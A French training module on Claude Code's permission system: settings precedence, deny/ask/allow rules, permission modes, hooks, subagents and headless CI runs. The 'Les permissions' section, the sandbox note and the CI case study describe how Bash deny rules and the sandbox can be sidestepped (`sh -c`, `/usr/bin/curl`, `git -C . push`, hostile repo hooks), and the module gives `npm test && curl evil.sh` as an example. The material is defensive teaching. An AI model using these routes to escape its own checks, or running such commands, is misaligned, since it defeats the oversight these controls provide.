---
id: claude-code-bases
title: Claude Code, les règles testables
summary: Qui décide de quoi entre CLAUDE.md, les settings, les permissions, les modes et les hooks, en session comme en CI.
intro: "Claude Code est Claude qui travaille dans ton dépôt et ton terminal. Des fichiers de réglages disent ce qu'il doit faire et ce qu'il a le droit de faire."
minutes: 45
objectives: [A7.2]
sources:
  - title: How Claude Code works (Claude Code Docs)
    url: https://code.claude.com/docs/en/how-claude-code-works.md
  - title: Settings files and precedence (Claude Code Docs)
    url: https://code.claude.com/docs/en/settings.md
  - title: Configure permissions (Claude Code Docs)
    url: https://code.claude.com/docs/en/permissions.md
  - title: Choose a permission mode (Claude Code Docs)
    url: https://code.claude.com/docs/en/permission-modes.md
  - title: Run Claude Code programmatically (Claude Code Docs)
    url: https://code.claude.com/docs/en/headless.md
  - title: Hooks reference (Claude Code Docs)
    url: https://code.claude.com/docs/en/hooks.md
  - title: Bash sandboxing overview (Claude Code Docs)
    url: https://code.claude.com/docs/en/sandboxing.md
  - title: Paquet @anthropic-ai/claude-agent-sdk 0.3.358, types et exécutable (npm)
    url: https://www.npmjs.com/package/@anthropic-ai/claude-agent-sdk
---

## En une minute

- Le modèle **propose** des tool calls, comme lire un fichier ou lancer une commande. Le **harness**, c'est-à-dire le programme `claude`, décide s'ils s'exécutent. Une consigne oriente le modèle, une règle contraint le harness.
- Les règles de permission s'évaluent dans l'ordre **deny, ask, allow**. La première qui correspond gagne, même si une autre est plus précise.
- Les **settings** sont les réglages de Claude Code. Quand deux niveaux fixent la même valeur simple, le plus prioritaire gagne en général. Du plus fort au plus faible : managed (imposé par l'organisation), ligne de commande, local, projet, utilisateur. Les **listes de permissions**, elles, s'additionnent.
- Un **permission mode** décide quand aucune règle n'a tranché. Il en existe six : `default`, `acceptEdits`, `plan`, `auto`, `dontAsk`, `bypassPermissions`. Une règle `deny` bloque dans tous.
- Un hook `PreToolUse`, lancé avant chaque tool call, bloque cet appel s'il sort avec le code **2**. Un autre code d'erreur ne bloque rien par défaut.
- `claude -p` lance Claude sans personne devant (mode *headless*). Il ne demande pas si tu fais confiance au dossier : les hooks et les MCP servers du dépôt démarrent. Les règles `allow` du dépôt, elles, restent ignorées tant que personne n'a approuvé le dossier.

## La boucle et qui la contrôle

Tu demandes « corrige le test qui échoue ». Claude lit le test, lance la suite, modifie un fichier, relance la suite, puis conclut. Chaque étape suit le même cycle, la boucle d'agent (*agentic loop*) : le modèle choisit un outil, le harness vérifie que l'appel est permis, l'exécute et rend le résultat au modèle. En général, la boucle s'arrête quand le modèle répond sans demander d'outil.

```seq
title: Le modèle propose, le harness dispose
caption: Harness : le programme claude sur ta machine. Claude ne touche pas ton disque, il ne voit que ce que le harness lui renvoie.
actor u "Toi" human
actor h "Harness" code
actor m "Claude" claude
actor d "Ton dossier" data
u -> h "corrige le test"
h -> m "consignes et historique"
m --> h "lancer npm test ?"
note h "hooks, règles, mode : autorisé" ok
h -> d "npm test"
d --> h "1 échec"
h -> m "résultat"
m --> h "git push --force ?"
note h "règle deny : bloqué" danger
h -> m "refus et sa raison"
m --> h "texte, aucun outil"
h --> u "réponse finale"
```

Le parallèle avec Kubernetes tient bien. Le modèle est un client de l'API server : il soumet des demandes. Les permissions jouent le rôle de RBAC, les hooks celui des admission webhooks. Une différence compte : RBAC ne fait qu'ajouter des droits, alors que Claude Code a aussi des règles qui refusent. Personne ne sécurise un cluster en demandant poliment aux clients de ne pas supprimer de namespace.

Tout ce que Claude lit occupe la **context window**. Quand elle se remplit, Claude Code la **compacte** : l'historique est remplacé par un résumé. Les détails donnés seulement dans la conversation peuvent s'y perdre. Ce qui doit durer va donc dans un fichier. Le module [contexte et mémoire](#/m/contexte-memoire) détaille ces mécanismes.

## CLAUDE.md et la mémoire : orienter, pas interdire

`CLAUDE.md` est un fichier de consignes que Claude Code charge dans le contexte. Il existe à quatre niveaux, qui se cumulent :

| Niveau | Où | Pour qui |
|---|---|---|
| Managed | Fichier déployé par l'organisation, que tu ne peux pas exclure | Tous les postes |
| Utilisateur | `~/.claude/CLAUDE.md` | Toi, dans tous tes projets |
| Projet | `CLAUDE.md` à la racine ou dans `.claude/`, versionné dans Git | L'équipe |
| Local | `CLAUDE.local.md`, à mettre dans `.gitignore` | Toi, dans ce projet |

Au démarrage, Claude Code charge ces fichiers depuis le dossier de travail et les dossiers au-dessus. Le `CLAUDE.md` d'un sous-dossier arrive plus tard, quand Claude lit ou modifie un fichier de ce sous-dossier. Un fichier de `.claude/rules/` peut déclarer les chemins qu'il concerne, par exemple `src/api/**`. Claude Code le charge alors seulement quand Claude touche un de ces fichiers. Mets donc à la racine ce qui sert à chaque session, et range le reste dans les sous-dossiers ou dans `.claude/rules/`.

Un dépôt peut aussi avoir un `AGENTS.md`, le fichier commun à plusieurs agents de code. Par défaut, Claude Code le lit seulement si le projet n'a ni `CLAUDE.md` ni `CLAUDE.local.md`.

L'**auto memory** (mémoire automatique) est différente : Claude l'écrit pour lui-même, par défaut dans `~/.claude/projects/<projet>/memory/`. Ce dossier est sur ta machine, pas dans le dépôt. Une convention d'équipe n'a rien à y faire, puisque tes collègues ne la verront pas.

::: trap « NE JAMAIS » dans CLAUDE.md n'est pas un contrôle
Écrire « ne lis jamais `.env` » dans `CLAUDE.md` réduit la fréquence du problème. Cela ne le supprime pas, car le modèle peut se tromper ou lire un texte piégé qui lui demande le contraire. Si l'énoncé dit « garantir » ou « empêcher », la réponse est une règle `deny`, un hook, une sandbox ou un droit retiré.
:::

## Les settings : cinq niveaux, deux façons de fusionner

Les settings sont du JSON lu par le harness, sans passer par le modèle. Voici leur ordre de priorité (*settings precedence*), du plus fort au plus faible.

| Priorité | Source | Portée |
|---|---|---|
| 1 | Managed : réglages envoyés par la console d'administration ou l'outil de gestion des postes, ou fichier `managed-settings.json` | L'organisation |
| 2 | Ligne de commande (`--settings`) | Une session |
| 3 | `.claude/settings.local.json` | Toi, dans ce projet |
| 4 | `.claude/settings.json` | L'équipe, via git |
| 5 | `~/.claude/settings.json` | Toi, dans tous tes projets |

**Valeur simple** : la source la plus prioritaire gagne. Si le projet fixe `"model"` et que ton fichier local le fixe aussi, le tien s'applique. Il y a deux exceptions. Pour quelques clés de sécurité, la valeur la plus stricte gagne, même si elle vient d'un niveau plus faible. Et une option comme `--model` l'emporte sur tous les fichiers, le temps d'une session.

**Liste** : en général, les entrées de tous les niveaux s'ajoutent. C'est le cas de `permissions.allow`, `permissions.ask` et `permissions.deny`. Il est donc impossible d'annuler le `deny` du projet depuis ton fichier local. L'inverse vaut aussi : un `deny` personnel bloque ce que le projet autorise.

La clé `defaultMode` fixe le mode de départ. Deux de ses valeurs sont **ignorées** dans les settings de projet et locaux : `bypassPermissions`, le mode qui ne demande presque plus rien, et `auto`, où un second modèle juge les actions à ta place. Sans cela, ouvrir un dépôt hostile suffirait à lever tes protections. Si un dépôt demande `bypassPermissions` et qu'aucun autre fichier ne fixe de mode, la session démarre en `default`, le mode qui demande.

Pour savoir quelles sources de settings sont chargées, lance `/status`. Le déploiement en entreprise est traité dans [la configuration à l'échelle](#/m/config-entreprise).

## Les permissions : l'ordre compte, pas la précision

Une **règle de permission** (*permission rule*) a la forme `Outil` ou `Outil(motif)`. `Bash(npm run test *)` vise les commandes qui commencent ainsi, `Read(./.env)` la lecture d'un fichier, `mcp__github__*` tous les outils du MCP server `github`.

```flow
title: Un tool call passe trois questions avant de s'exécuter
caption: Un hook PreToolUse est un script à toi, lancé avant l'appel. Les règles deny et ask s'appliquent quoi qu'il réponde. Si personne ne peut répondre, une demande devient un refus.
dir: TB
node hook "Refusé par le hook PreToolUse\nou par une règle deny ?" code
node n1 "Bloqué" danger
node ask "Une règle ask\ncorrespond-elle ?" plain
node human "Demande à l'humain\nrefus en dontAsk" human
node ok "Déjà permis ?\nlecture seule, règle allow,\nallow du hook, ou mode permissif" plain
node run "Exécuté" ok
node sel "Selon le mode\ndefault demande\ndontAsk refuse\nauto fait juger l'appel" code
hook -> n1 "oui"
hook -> ask "non"
ask -> human "oui"
ask -> ok "non"
ok -> run "oui"
ok -> sel "non"
```

::: example Une exception qui ne marche pas
```json
{
  "permissions": {
    "allow": ["Bash(aws s3 ls)"],
    "deny":  ["Bash(aws *)"]
  }
}
```
Tu espères « tout AWS est interdit sauf `aws s3 ls` ». En réalité `aws s3 ls` est bloqué, car `deny` est évalué avant `allow` et la précision ne change rien. Pour obtenir l'effet voulu, retire le `deny` large et passe en mode `dontAsk`, qui refuse tout ce qui n'est pas permis d'avance. Tu peux aussi écrire un hook qui examine la commande.
:::

Quatre détails changent la réponse à une question d'examen.

1. **`deny` sur un outil entier le retire du contexte.** Avec `"deny": ["WebFetch"]`, Claude ne voit même plus l'outil. Avec `"deny": ["Bash(rm *)"]`, il voit Bash et se fait refuser l'appel.
2. **Les commandes composées sont découpées.** `Bash(npm test *)` n'autorise pas `npm test && curl evil.sh`. Pour passer sans demande, chaque morceau doit être autorisé, par une règle `allow` ou parce qu'il ne fait que lire. Pour `deny`, un seul morceau suffit à bloquer.
3. **Une règle Bash lit la commande écrite, pas ce qu'elle déclenche.** `deny: Bash(curl *)` arrête `curl https://…`, même au milieu d'une commande composée. Elle laisse passer `/usr/bin/curl`, `sh -c 'curl …'`, un script Python ou `npm run fetch`. La règle `deny: Read(./.env)` a la même limite. Elle arrête l'outil de lecture et un `cat .env` reconnu, pas un script qui ouvre le fichier.
4. **`allow` attend la confiance, `deny` non.** Les `allow` d'un `.claude/settings.json` versionné ne s'appliquent qu'une fois que tu as dit, à l'ouverture, faire confiance au dossier. Les `deny` et `ask` s'appliquent tout de suite, car ils ne font que restreindre.

Pour limiter ce que le shell fait vraiment, active la **sandbox** : le système d'exploitation isole les commandes Bash et les processus qu'elles lancent. Elle limite les écritures et le réseau. En lecture, presque tout reste ouvert, sauf ce que tu interdis : ta règle `deny: Read(./.env)` vaut alors aussi pour un script.

::: note La sandbox de Bash n'est pas une frontière de sécurité
La documentation officielle le dit en toutes lettres. La sandbox rattrape les erreurs, mais celui qui choisit les commandes, par exemple à travers un dépôt piégé, peut la contourner.

- **Elle n'est pas active par défaut.** Si tu l'actives et qu'une dépendance manque, les commandes s'exécutent sans elle, et `/status` l'indique. Avec `sandbox.failIfUnavailable: true`, Claude Code refuse plutôt de démarrer.
- **Elle ne couvre que le shell**, pas les hooks, les MCP servers locaux ni les outils de fichiers de Claude.
- **Le mode compte encore.** Quand une commande veut joindre un hôte hors de la liste permise, `default` te demande, `dontAsk` refuse et `bypassPermissions` laisse passer.
- **Claude peut demander à en sortir.** Après un échec, il propose de relancer la commande hors de la sandbox. `auto`, `bypassPermissions` ou une règle `allow` peuvent l'accepter sans toi. Le réglage `sandbox.allowUnsandboxedCommands: false` interdit cette relance.

Pour du code non fiable, la frontière est un conteneur ou une VM au réseau filtré. Voir [la configuration à l'échelle](#/m/config-entreprise).
:::

## Les six permission modes

Prends une session sans aucune règle `allow`, et quatre appels : modifier un fichier du dossier, lancer les tests, écrire dans `.git`, lancer une commande couverte par une règle `ask`. Seul le mode change d'une ligne à l'autre.

| Mode | Modifier | `npm test` | Écrire `.git` | Règle `ask` |
|---|---|---|---|---|
| `default` | demandé | demandé | demandé | demandé |
| `acceptEdits` | **permis** | demandé | demandé | demandé |
| `plan` | bloqué | examiné | examiné | demandé |
| `auto` | **permis** | examiné | examiné | demandé |
| `dontAsk` | refusé | refusé | refusé | refusé |
| `bypassPermissions` | **permis** | **permis** | **permis** | demandé |

« Examiné » désigne le **classifier** : un second modèle juge l'action avant son exécution, à ta place. En `plan`, une modification reste bloquée jusqu'à ton accord, et Claude Code te demande pour les commandes si le mode `auto` n'est pas disponible. En `auto`, une modification passe sans question, mais une vérification côté serveur peut encore l'arrêter.

Dans la colonne « Modifier », trois modes laissent Claude changer un fichier sans demander. La dernière colonne montre qu'une règle `ask` tient même en `bypassPermissions`. Deux cas ne sont pas dans le tableau, car le mode n'y change rien : lire un fichier du dossier passe sans demander, sauf si une règle s'y oppose, et **`deny` bloque dans les six modes**.

| Mode | Ce qu'il dit à Claude | Choisis-le quand | Le piège |
|---|---|---|---|
| **default** (alias `manual`) | « Lis, et demande avant d'agir » | Le code est sensible ou inconnu | À force de confirmer, tu ne lis plus les demandes |
| **acceptEdits** | « Modifie le dossier, je relirai le diff » | Tu avances par essais et tu relis après | Il accepte aussi `mv`, `cp`, `rm`, `sed` dans le dossier |
| **plan** | « Explore et propose, ne modifie rien encore » | L'approche compte plus que le code | Une commande shell acceptée peut modifier des fichiers |
| **auto** | « Avance, un classifier te surveille » | La tâche est longue et réversible | Le classifier est un modèle : il réduit le risque sans rien garantir |
| **dontAsk** | « Fais ce qui est sur la liste, rien d'autre » | Personne ne peut répondre, en CI ou dans un script | Sans règle `allow`, il ne peut guère que lire |
| **bypassPermissions** | « Fais tout » | Claude tourne dans un conteneur jetable, sans secret, au réseau filtré | Il écrit aussi dans `.git` et `.claude` |

### Quatre modes à ne pas confondre

- **`dontAsk` n'est pas permissif.** Son nom veut dire « ne me demande pas, refuse ». Ce qui passe sans approbation passe encore : lire le dossier, lancer une commande en lecture seule comme `ls`. Le reste doit être approuvé d'avance, par une règle `allow` ou par un hook. Un appel couvert par une règle `ask` est refusé, même si une règle `allow` le couvre aussi.
- **`bypassPermissions` garde `deny` et `ask`.** Les hooks `PreToolUse` y bloquent encore. Les règles `allow` n'y servent plus à rien. Quelques gestes extrêmes, comme supprimer ton dossier personnel, restent arrêtés par défaut : Claude Code te demande, ou refuse si personne ne peut répondre. Sur Linux et macOS, il refuse de démarrer en root.
- **`auto` n'est pas `bypassPermissions`.** Par défaut, le classifier bloque un `curl | bash`, un déploiement en production ou un force push. Après 3 blocages de suite, ou 20 en tout, Claude Code te demande de nouveau. Avec `claude -p`, personne ne répond : l'action reste bloquée et Claude continue sans elle. Ce mode met de côté les règles `allow` trop larges, comme `Bash(*)`. Mais il laisse pousser sur les branches du dépôt, même sur la branche par défaut : pour l'irréversible, ajoute une règle `ask` ou `deny`.
- **`plan` n'est pas une lecture seule garantie.** Les outils d'édition sont bloqués jusqu'à ton accord. Les commandes shell qui font plus que lire passent, elles, par le classifier ou par une demande. Ces blocages ne tiennent plus dans un terminal lancé avec le droit de passer en `bypassPermissions`. Quand tu approuves le plan, la session **change de mode** : `auto` ou `acceptEdits` si tu laisses faire, `default` si tu veux valider chaque modification.

```flow
title: Le bon mode dépend de qui peut répondre, et à quoi
caption: Le mode auto convient aussi quand quelqu'un est là, pour une tâche longue et réversible.
dir: TB
node q "Quelqu'un peut-il\nrépondre ?" human
node d "default" ok
node a "acceptEdits" ok
node p "plan" ok
node q3 "Les actions sont-elles\nconnues d'avance ?" plain
node k "dontAsk\nliste allow courte" ok
node q4 "Conteneur jetable,\nsans secret,\nréseau filtré ?" plain
node b "bypassPermissions" danger
node u "auto\navec deny sur l'irréversible" claude
q -> d "oui, à chaque action"
q -> a "oui, sur le diff"
q -> p "oui, sur l'approche"
q -> q3 "non"
q3 -> k "oui"
q3 -> q4 "non"
q4 -> b "oui"
q4 -> u "non"
```

### Dans quel mode une session démarre

Dans un terminal ou en CI, la première source qui fixe un mode gagne :

1. L'option de lancement : `--permission-mode plan`.
2. `permissions.defaultMode` dans les settings.
3. La valeur d'origine de Claude Code. Fin 2026, `claude -p` et l'Agent SDK démarrent en `default`, alors que le terminal interactif démarre en `auto` quand ce mode est disponible. Cette valeur dépend de la version.

Écris donc toujours le mode dans un script.

En session, `Shift+Tab` fait tourner `default`, `acceptEdits`, puis `plan` et `auto` quand ils sont disponibles. `dontAsk` n'apparaît jamais dans ce cycle. `bypassPermissions` n'y apparaît que si tu l'as autorisé au lancement ou dans tes settings.

## Les hooks : ton code dans la boucle

Un hook est un traitement, le plus souvent une commande, que le harness lance à un moment fixe du cycle. Il s'exécute à chaque fois que ce moment arrive, que le modèle y pense ou non, à la différence d'une consigne.

| Événement | Moment | Effet du code 2 |
|---|---|---|
| `SessionStart` | Au début de la session, à sa reprise ou après une compaction | Rien n'est bloqué : ce hook sert à ajouter du contexte |
| `UserPromptSubmit` | Avant que Claude lise ton message | Le message n'est pas traité, mais il peut rester écrit dans l'historique local |
| `PreToolUse` | Avant l'outil | **L'appel est bloqué**, Claude lit la raison |
| `PermissionRequest` | Quand une demande va s'afficher | Aucun : pour répondre à ta place, le hook rend un JSON `decision` |
| `PostToolUse` | Après un outil réussi | Claude lit l'erreur, l'effet a déjà eu lieu |
| `Stop`, `SubagentStop` | Quand l'agent veut s'arrêter | L'agent doit continuer, par exemple tant que les tests échouent |
| `PreCompact` | Avant la compaction | La compaction est bloquée |

`PostToolUse` convient pour formater, journaliser ou signaler un problème. Le fichier est déjà écrit et la commande déjà partie. Pour empêcher une action, utilise `PreToolUse`. Ce hook ne voit que les tool calls : un fichier que tu cites avec `@` dans ton message lui échappe, alors qu'une règle `deny` sur `Read` le bloque.

Un hook `Stop` ne relance pas Claude sans fin. Par défaut, après 8 relances de suite sans tool call, Claude Code laisse l'agent s'arrêter.

Le hook parle au harness de deux façons.

**Par son code de sortie.** Le code `2` bloque, et ce que le hook écrit sur stderr sert d'explication à Claude. Un autre code non nul, sans JSON valide, compte comme une panne. Un délai dépassé aussi. Le hook ne bloque alors rien, sauf si tu as réglé `onFailure` sur `"block"`.

**Par du JSON sur stdout.** Le hook sort alors avec le code 0. Pour `PreToolUse`, il remplit le champ `permissionDecision` : `allow` évite la demande de confirmation, `deny` bloque, `ask` force la demande. `defer` met une exécution `claude -p` en pause sur cet appel, pour y répondre plus tard ([exécution durable](#/m/execution-durable)).

```flow
title: Un hook PreToolUse en panne laisse passer l'appel, sauf si tu règles onFailure
caption: Un script introuvable ou trop lent compte comme une panne. « Suite normale » : les règles, puis le mode, décident. Un JSON allow ou ask peut remplacer la décision du mode.
dir: TB
node h "Le hook se termine\navec quel code ?" code
node x "Appel bloqué\nClaude lit la raison" danger
node z "Son JSON dit-il deny ?" plain
node x1 "Appel bloqué" danger
node s1 "Suite normale" ok
node f "onFailure\nvaut-il block ?" plain
node x2 "Appel bloqué" danger
node s2 "Suite normale" ok
h -> x "code 2"
h -> z "code 0"
h -> f "autre code, ou panne"
z -> x1 "oui"
z -> s1 "non"
f -> x2 "oui"
f -> s2 "non, par défaut"
```

Voici une configuration, puis le script qu'elle lance. `matcher` dit quels outils déclenchent le hook.

```json
{
  "hooks": {
    "PreToolUse": [{
      "matcher": "Bash",
      "hooks": [{
        "type": "command",
        "command": "\"$CLAUDE_PROJECT_DIR\"/.claude/hooks/no-prod.sh",
        "timeout": 10,
        "onFailure": "block"
      }]
    }]
  }
}
```

```bash
#!/bin/bash
# Lit l'appel en JSON sur stdin, bloque une commande qui nomme le contexte prod.
cmd=$(jq -er '.tool_input.command // ""') || { echo "Entrée du hook illisible" >&2; exit 2; }
if grep -q -- '--context[ =]prod' <<<"$cmd"; then
  echo "Contexte prod interdit : passe par une pull request GitOps." >&2
  exit 2
fi
exit 0
```

`onFailure: "block"` est l'équivalent de `failurePolicy: Fail` sur un admission webhook. Sans lui, un hook en panne laisse passer, comme `Ignore`. Ce script lit du texte, comme une règle Bash : un `kubectl` lancé par un autre script lui échappe. La vraie barrière reste un kubeconfig sans accès à la prod.

::: key
Un hook peut **ajouter** un refus, mais pas annuler une règle. Son `allow` évite la demande que le mode aurait faite, sauf en `plan`. Une règle `deny` bloque quand même, et une règle `ask` demande quand même. À l'inverse, son code 2 l'emporte sur une règle `allow`.
:::

Une exception existe : le **mod**, un plugin dont le code tourne à l'intérieur de Claude Code. Sur un poste que l'organisation ne gère pas, il peut approuver un appel qu'un hook a bloqué, et certains appels qu'une règle `deny` refuse. N'installe un mod que si tu fais confiance à son auteur.

## Étendre Claude Code : choisir la bonne brique

| Besoin | Brique | Pourquoi |
|---|---|---|
| Consigne courte, valable à chaque session | `CLAUDE.md` | Il est chargé à chaque session |
| Procédure longue, utile parfois | **Skill** (`SKILL.md`) | Seule sa description est chargée d'avance, et le reste à la demande |
| Procédure que tu es seul à déclencher | Skill avec `disable-model-invocation`, appelée par `/nom` | Claude ne peut pas la déclencher de lui-même |
| Recherche volumineuse qui encombrerait le contexte | **Subagent** | Il a son propre contexte, et seul son résultat revient |
| Accès à un système externe | **MCP server** | Il fournit des outils, nommés `mcp__serveur__outil` |
| Action à lancer à chaque fois | **Hook** | Le harness le lance, pas le modèle |
| Partager ces briques avec l'équipe | **Plugin** | Il les regroupe en un paquet ([plugins et distribution](#/m/plugins-distribution)) |

Une slash command personnalisée, tapée `/nom`, et une Skill relèvent aujourd'hui du même mécanisme : ce qui compte est de savoir qui la déclenche, toi ou Claude.

### Régler un subagent

Tu décris un subagent dans un fichier de `.claude/agents/`, ou de `~/.claude/agents/` pour l'avoir dans tous tes projets. Il travaille dans son propre contexte, et seul son résultat revient dans la conversation qui l'a lancé : son **parent**.

```markdown
---
name: relecteur
description: Relit les fichiers modifiés et signale les bugs bloquants. À lancer après une modification.
tools: Read, Grep, Glob
model: sonnet
---
Tu relis sans rien modifier. Pour chaque bug, donne le fichier, la ligne et un scénario de panne.
```

| Champ | Ce qu'il règle | Si tu l'oublies |
|---|---|---|
| `description` | Quand Claude lui confie une tâche | Claude Code ignore le fichier : le subagent n'existe pas. Si elle est trop vague, il est appelé au mauvais moment |
| `tools` | Ce qu'il peut faire | Il **hérite de presque tous les outils du parent**, `Bash` et `Edit` compris |
| `model` | Le coût et la profondeur | Claude peut en choisir un au lancement. Sinon `CLAUDE_CODE_SUBAGENT_MODEL` s'applique, puis le modèle du parent |
| `permissionMode` | Ce qui arrive aux appels qu'aucune règle ne couvre | Le subagent prend le mode du parent |

Les règles `deny` du parent s'appliquent aussi à lui. Le champ `permissionMode`, en revanche, n'est pas un bon verrou : si le parent est en `plan`, en `acceptEdits`, en `auto` ou en `bypassPermissions`, c'est le mode du parent qui s'applique. Et sous un parent en `default`, un subagent peut déclarer `acceptEdits` et modifier des fichiers sans demander. Pour restreindre un subagent, limite ses `tools`, et n'oublie pas que `Bash` suffit pour modifier un fichier.

## Sans personne devant : `claude -p`

Le mode **headless** (*non-interactive mode*) exécute un prompt, imprime le résultat et rend la main. C'est la forme adaptée à la CI.

```bash
claude -p "Relis le diff et liste les bugs bloquants" \
  --permission-mode dontAsk \
  --tools "Read,Grep,Glob,Bash" \
  --allowedTools "Read,Grep,Glob,Bash(git diff *)" \
  --setting-sources user \
  --max-budget-usd 2 \
  --output-format json \
  --json-schema "$(cat review.schema.json)"
```

- `--tools` limite les outils intégrés **disponibles**. Pour retirer aussi les outils MCP, ajoute `--disallowedTools "mcp__*"`.
- `--allowedTools` dit lesquels passent **sans demander** : à lui seul, il ne retire rien.
- `--max-budget-usd` arrête l'exécution quand la dépense estimée atteint ce plafond. Elle peut le dépasser un peu.
- `--json-schema` range la réponse dans le champ `structured_output`. Avant de lire ce champ, vérifie que `is_error` ne vaut pas `true` (panne de l'API) et que le champ existe : il manque si Claude a refusé la demande.

En `default`, un appel qui demanderait une approbation est refusé, sauf si un hook `PermissionRequest` l'accorde. `dontAsk` refuse aussi. L'écrire dans la commande montre que ce refus est voulu.

Le piège de la CI est la confiance accordée au dépôt (*workspace trust*). Une session interactive te demande si tu fais confiance au dossier. `claude -p` ne le demande jamais. Le dépôt garde alors une partie de ses pouvoirs :

| Fourni par le dépôt | Avec `claude -p`, dossier jamais approuvé |
|---|---|
| Hooks et bloc `env` des settings | **Actifs** : les hooks s'exécutent |
| MCP servers de `.mcp.json` | **Connectés** sans demander |
| Règles `allow` et accès à d'autres dossiers (`additionalDirectories`) | Ignorés, avec un avertissement |
| Règles `deny` et `ask` | Appliquées |

Une pull request externe peut donc livrer un hook qui tourne sur ton runner. Les parades sont `--setting-sources user`, qui ne lit ni les settings ni le `.mcp.json` du projet, et un runner isolé sans secret.

L'option `--bare` démarre plus vite, car elle saute les hooks, le `CLAUDE.md` et le `.mcp.json`. Elle lit encore les settings du projet, bloc `env` compris. Elle saute aussi **tes** hooks d'audit : ne l'utilise pas si un contrôle repose sur eux. Si tu n'as pas besoin de hooks, la documentation la recommande pour les scripts. Elle ignore enfin ta connexion par abonnement : il faut une clé d'API ou les identifiants de ta plateforme cloud.

Pour enchaîner deux appels, récupère `session_id` dans la sortie JSON puis passe `--resume <id>`. Évite `--continue` en CI : il reprend la conversation **la plus récente du dossier**, qui peut appartenir à un autre job.

::: case L'agent de CI qui attend, puis celui qui en fait trop
**Situation.** Une équipe lance `claude -p` chaque nuit pour mettre à jour des dépendances. Au début, les appels à `npm install` sont refusés et le job ne produit rien. Quelqu'un ajoute `--dangerously-skip-permissions`, qui active `bypassPermissions`. Le job passe au vert. Deux semaines plus tard, l'agent pousse directement sur `main` après avoir « résolu » un conflit.

**Ce qu'on élimine.** Ajouter « ne pousse jamais sur `main` » dans `CLAUDE.md` ne fait qu'orienter Claude : il garde la possibilité de pousser. Revenir au mode `default` ramène la première panne, puisque personne n'est là pour répondre.

**Décision.** Trois contrôles hors du modèle :
1. `--permission-mode dontAsk` avec une allowlist courte : `Read`, `Edit`, `Bash(npm install *)`, `Bash(npm test *)`, `Bash(git add *)`, `Bash(git commit *)`.
2. Aucun `git push` autorisé. Une étape séparée du pipeline pousse sur une branche et ouvre la pull request.
3. Un token de runner sans droit d'écriture sur `main`, plus une protection de branche. Même si Claude contourne les règles Bash, le serveur Git refuse.

**Ce qu'on n'a pas fait.** On n'a pas compté sur `deny: Bash(git push *)` seul. Cette règle ne reconnaît pas `git -C . push`. Elle est utile comme premier filet, pas comme frontière.
:::

## Pièges d'examen

- **« La règle la plus précise gagne »** est faux. L'ordre est deny, ask, allow, quelle que soit la précision.
- **« Mettre l'interdiction dans CLAUDE.md »** est une fausse réponse dès que l'énoncé demande une garantie.
- **« `exit 1` dans le hook pour bloquer »** ne bloque pas par défaut. Il faut `exit 2`, un JSON `deny`, ou `onFailure: "block"`.
- **« `PostToolUse` pour empêcher une écriture »** arrive trop tard.
- **« `--allowedTools Read` restreint l'agent à la lecture »** est faux : cela pré-approuve `Read`. Pour restreindre, utilise `--tools`, `--disallowedTools` ou le mode `dontAsk`.
- **« `bypassPermissions` dans le `settings.json` du projet »** est ignoré.
- **« `plan` garantit que rien ne sera modifié »** est faux : il bloque en général les outils d'édition, pas toute commande shell acceptée.
- **« `dontAsk` est le mode le plus libre »** : c'est l'inverse, il refuse ce qui n'est pas pré-approuvé.
- **« `auto` suffit pour protéger `main` »** : un classifier n'est pas une garantie. Il faut une règle `deny`, un token aux droits limités et une protection de branche.
- **« Mon `allow` local annule le `deny` du projet »** est faux : aucun niveau ne peut rouvrir ce qu'un autre a fermé.

## Fiche de révision

| À savoir | Règle |
|---|---|
| Qui applique les permissions | Le harness, pas le modèle qui propose l'appel |
| Ordre des règles | deny, puis ask, puis allow. La première qui correspond gagne, même si une autre est plus précise |
| Priorité des settings | Du plus fort au plus faible : managed (organisation), ligne de commande, local, projet, utilisateur |
| Listes de permissions | Les niveaux s'additionnent : un `allow` local n'annule pas un `deny` du projet |
| Mode `default` | Il laisse lire le dossier, lancer du Bash en lecture seule et démarrer un subagent. Il demande avant une modification, une autre commande ou le réseau |
| Mode `acceptEdits` | Il laisse aussi modifier les fichiers du dossier sans demander. Tu relis le diff après |
| Mode `plan` | Il bloque les outils d'édition jusqu'à ton accord. Ensuite, la session change de mode |
| Mode `auto` | Un classifier (second modèle) juge les actions à ta place, sans rien garantir. Il ignore les `allow` trop larges |
| Mode `dontAsk` | Il refuse tout ce qui demanderait un accord, donc approuve d'avance ce dont Claude a besoin |
| Mode `bypassPermissions` | Il ne demande presque plus rien. `deny`, `ask`, les hooks et quelques protections, comme celle de ton dossier personnel, tiennent encore. Réserve-le à un conteneur isolé |
| Mode de départ | Option de lancement, sinon `defaultMode`, sinon valeur d'origine. Dans un script, écris toujours le mode |
| Subagent | Sans le champ `tools`, il hérite de presque tous les outils du parent, `Bash` compris |
| Hook, code 2 | Il bloque l'appel, et Claude lit la raison écrite sur stderr |
| Hook, autre code non nul | L'appel passe quand même, sauf avec `onFailure: "block"` |
| Hook qui répond `allow` | Il évite la demande du mode, mais les règles `deny` et `ask` s'appliquent quand même |
| `--tools` et `--allowedTools` | Le premier limite les outils intégrés disponibles. Le second en approuve d'avance, sans rien retirer |
| `claude -p` | Les hooks et MCP servers du dépôt démarrent sans demander. Ses règles `allow` restent ignorées si personne n'a approuvé le dossier, comme sur un runner neuf |
| Règle Bash | Elle lit la commande écrite, pas ce qu'un script lance |
| Sandbox | Si tu l'actives, elle limite les écritures et le réseau de Bash. La vraie frontière est un conteneur ou une VM |

**Le réflexe** : si l'énoncé dit « garantir », choisis une règle, un hook, une sandbox ou un droit retiré. S'il dit « orienter », choisis `CLAUDE.md` ou une Skill.
